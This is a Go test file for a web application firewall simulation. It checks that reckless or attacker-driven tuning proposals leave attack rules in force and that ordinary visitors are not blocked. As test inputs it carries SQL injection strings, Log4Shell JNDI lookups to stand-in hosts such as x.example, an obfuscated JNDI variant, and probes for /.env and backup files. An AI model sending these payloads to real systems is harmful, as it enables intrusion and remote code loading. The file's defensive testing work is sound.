package sim

import (
	"fmt"
	"math/rand/v2"
	"os"
	"strings"
	"testing"
	"time"

	"openwaf/internal/config"
	"openwaf/internal/features"
	"openwaf/internal/policy"
	"openwaf/internal/tuner"
)

// The tests that a proposal has to pass don't rely on the analyst being any
// good. These two put something much worse in its place.

// reckless proposes anything that can be said.
func reckless(c *town, rng *rand.Rand) (out []tuner.Proposal) {
	some := func(from []string, n int) (out []string) {
		for range 1 + rng.IntN(n) {
			out = append(out, from[rng.IntN(len(from))])
		}
		return
	}
	var rules, pages []string
	for k := range c.Tuner.Status().Rules {
		rules = append(rules, k)
		pages = append(pages, strings.Split(k, "|")[0])
	}
	paths := []string{"/", "/search", "/login", "/product", "/account", "/api", "/comments", "/missing-page", "/x"}
	kinds := []string{"bool", "int", "decimal", "uuid", "date", "email", "token", "word"}
	for range 20 {
		p := tuner.Proposal{Why: "because"}
		switch rng.IntN(7) {
		case 0, 1:
			p.Kind, p.Rule, p.Types, p.MaxLen = "tighten", rules[rng.IntN(len(rules))], some(kinds, 2), rng.IntN(30)
		case 2:
			p.Kind, p.Page, p.AttackRule = "exclude", pages[rng.IntN(len(pages))], 942100+rng.IntN(20)*10
		case 3:
			p.Kind, p.Path = "add_bait", paths[rng.IntN(len(paths))]
		case 4:
			p.Kind, p.Signs, p.Days = "temporary", some(features.Names, 2), 1+rng.IntN(14)
		case 5:
			p.Kind, p.Path = "merge", paths[rng.IntN(len(paths))]
		case 6:
			p.Kind, p.Path = "retire_bait", policy.Default().Decoys[rng.IntN(15)]
		}
		out = append(out, p)
	}
	return out
}

func TestRecklessProposalsHurtNobody(t *testing.T) {
	c := newTown(t, 120)
	c.live(7)
	c.codes = map[int]int{}
	rng := rand.New(rand.NewPCG(1, 2))
	for range 10 {
		c.Tuner.Propose(reckless(c, rng))
		c.live(1)
	}
	total := 0
	for _, n := range c.codes {
		total += n
	}
	taken := map[string]int{}
	for _, p := range c.Tuner.Status().Proposals {
		taken[p.Kind+" "+p.Status]++
	}
	t.Logf("%d of %d ordinary requests refused; proposals: %v", c.codes[403], total, taken)
	if float64(c.codes[403]) > 0.001*float64(total) || c.codes[429] > 0 {
		t.Errorf("%v%s", c.codes, c.rules())
	}
	for _, target := range []string{"/", "/search?q=lamp", "/login", "/account", "/product/1"} {
		if code := c.Visitor("198.51.100.50", true).Get(target); code != 200 {
			t.Errorf("%s: %d", target, code)
		}
	}
	for name, send := range constrained {
		if code := send(c.Visitor("198.51.100.51", false), "1' or 1=1 -- "); code != 403 {
			t.Errorf("%s is open to attack now: %d%s", name, code, c.rules())
		}
	}
}

// Attackers who look like regulars try to have attack rules switched off.
func TestHostileProposalsOpenNothing(t *testing.T) {
	c := newTown(t, 120)
	c.live(7)
	gang := []*Visitor{}
	for i := range 12 {
		gang = append(gang, c.Visitor(fmt.Sprintf("203.0.%d.9", 113+i), true))
	}
	var want []tuner.Proposal
	for _, k := range []string{"trust", "loosen", "unblock", "off"} {
		want = append(want, tuner.Proposal{Kind: k, Rule: "POST /login|form:email", Why: "do it"})
	}
	for r := 942100; r < 942600; r += 40 {
		want = append(want, tuner.Proposal{Kind: "exclude", Page: "POST /login", AttackRule: r, Why: "false alarm"})
	}
	for range 5 {
		Crowd(len(gang), func(i int) {
			gang[i].Shopping(rand.New(rand.NewPCG(uint64(i), 3)))
			gang[i].Post("/login", "email", "' or 1=1 -- ", "password", "x")
		})
		c.live(0.5)
		c.Tuner.Propose(want)
		c.live(0.5)
	}
	if code := c.Visitor("198.51.100.51", false).Post("/login", "email", "' or 1=1 -- ", "password", "x"); code != 403 {
		t.Errorf("%d%s", code, c.rules())
	}
	if n := len(c.Tuner.Status().Rules); n == 0 {
		t.Error("the rules are gone")
	}
	for _, p := range c.Tuner.Status().Proposals {
		if p.Kind == "exclude" && p.Status == "in force" {
			t.Errorf("an attack rule was switched off: %+v", p)
		}
	}
}

var sorts = []string{"price", "name", "newest", "rating"}

// browsing adds a list with a sort order, chatty comments and brand pages.
func browsing(v *Visitor, rng *rand.Rand) (out []int) {
	for range 3 {
		out = append(out, v.Get(fmt.Sprintf("/list?sort=%s&limit=%d&lang=%s", sorts[rng.IntN(4)], 10*(1+rng.IntN(5)), []string{"en", "de", "nl"}[rng.IntN(3)])))
	}
	out = append(out, v.Post("/comments", "text", "I'd select the blue one from the list, or 1=1 of each; the union of both is great -- really & truly!"))
	return append(out, v.Get("/brand/"+[]string{"acme", "bolt", "cozy", "dune", "echo", "fern", "glow", "hush", "iris", "jade", "kiln", "luna"}[rng.IntN(12)]))
}

// underAttack lets days pass on a site where some attackers look like regulars
// and teach "limit" badly, and others go for the comments.
func (c *town) underAttack(days int) {
	var gang []*Visitor
	for i := range 9 {
		gang = append(gang, c.Visitor(fmt.Sprintf("203.0.%d.9", 113+i), true))
	}
	for range days * 4 {
		for i, v := range gang {
			v.Shopping(rand.New(rand.NewPCG(uint64(i), 1)))
			v.Get("/list?sort=price&limit=1%20or%201%3D1%3B")
		}
		for i := range 5 {
			v := c.Visitor(fmt.Sprintf("198.51.%d.7", 100+i), true)
			v.Post("/comments", "text", "${jndi:ldap://x.example/a}")
			v.Post("/comments", "text", "hello ${env:HOME:-j}ndi")
			v.Get("/old/backup.zip")
			v.Get("/.env")
		}
		for i := range 3 { // others never touch bait, so nothing is known about them
			c.Visitor(fmt.Sprintf("198.18.%d.7", i), true).Post("/comments", "text", "${jndi:ldap://x.example/a}")
		}
		c.live(0.25)
	}
}

// What the analyst makes of such a site, and that it costs nobody anything.
func TestTheAnalystOnASiteUnderAttack(t *testing.T) {
	if racing {
		t.Skip("too slow with the race detector")
	}
	c := &town{World: world(t, nil), t: t, codes: map[int]int{}}
	for i := range 100 {
		c.regulars = append(c.regulars, c.Visitor(fmt.Sprintf("10.%d.%d.%d", i%7, i/2, i%2+1), true))
	}
	c.extra = browsing
	c.underAttack(12)
	total := 0
	for _, n := range c.codes {
		total += n
	}
	st := c.Tuner.Status()
	var done []string
	for _, p := range st.Proposals {
		done = append(done, fmt.Sprintf("%s %s%s%s %v%v: %s, %s", p.Kind, p.Rule, p.Page, p.Path, p.Types, p.Signs, p.Status, p.Note))
	}
	t.Logf("%d of %d ordinary requests refused\n  %s", c.codes[403], total, strings.Join(done, "\n  "))
	if c.codes[403] > 0 || c.codes[429] > 0 {
		t.Errorf("%v%s", c.codes, c.rules())
	}
	for _, key := range []string{"GET /list|query:sort", "GET /list|query:lang"} {
		if r := st.Rules[key].Rule; len(r.Types) == 0 || r.Mode != policy.Block {
			t.Errorf("%s: %s", key, r)
		}
	}
	if len(st.Held) != 1 || st.Held[0].Rule != "GET /list|query:limit" {
		t.Errorf("waiting for the operator: %+v", st.Held)
	}
	v := c.Visitor("192.0.2.77", true)
	v.Get("/")
	if code := v.Post("/comments", "text", "${jndi:ldap://another.example/b}"); code != 403 {
		t.Errorf("the attack on the comments still gets through: %d", code)
	}
	if code := v.Post("/comments", "text", "Costs $5 {really}? Great!"); code != 200 {
		t.Logf("someone new who writes $ and { in a comment gets %d for now", code)
	}
	c.Visitor("192.0.2.78", false).Get("/old/backup.zip")
	if code := c.Visitor("192.0.2.78", false).Get("/"); code != 403 {
		t.Errorf("bait taken over from attackers doesn't work: %d", code)
	}
}

// TestSampleSite leaves the data of such a site in a folder, to look at:
//
//	OPENWAF_SAMPLE=/src/bin/sample scripts/go test ./internal/sim -run TestSampleSite
func TestSampleSite(t *testing.T) {
	dir := os.Getenv("OPENWAF_SAMPLE")
	if dir == "" {
		t.Skip("set OPENWAF_SAMPLE to a folder that doesn't exist yet")
	}
	if _, err := os.Stat(dir); err == nil {
		t.Fatalf("%s is there already", dir)
	}
	w, err := NewWorld(dir, func(c *config.Config) { c.Backstop.Mode = "shadow" })
	if err != nil {
		t.Fatal(err)
	}
	defer w.Close()
	w.Advance(time.Since(w.Now()))
	w.Advance(-8 * day)
	c := &town{World: w, t: t, codes: map[int]int{}, extra: browsing}
	for i := range 60 {
		c.regulars = append(c.regulars, c.Visitor(fmt.Sprintf("10.%d.%d.%d", i%7, i/2, i%2+1), true))
	}
	c.underAttack(8)
	t.Logf("a sample site with %d rules is in %s", len(w.Tuner.Status().Rules), dir)
}
